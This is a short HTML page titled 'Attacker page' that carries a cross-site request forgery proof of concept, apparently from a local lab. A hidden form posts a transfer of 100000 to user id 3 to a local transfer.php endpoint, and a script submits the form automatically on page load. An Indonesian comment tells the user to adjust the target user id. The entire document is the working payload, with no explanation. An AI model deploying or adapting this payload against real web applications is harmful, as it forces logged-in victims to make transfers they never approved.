<!doctype html>
<html>
  <body>
    <h3>Attacker page</h3>

    <form action="http://127.0.0.1:8001/transfer.php" method="POST" id="csrfForm">
      <!-- sesuaikan target user id -->
      <input type="hidden" name="to_user_id" value="3">
      <input type="hidden" name="amount" value="100000">
    </form>

    <script>
      document.getElementById('csrfForm').submit();
    </script>
  </body>
</html>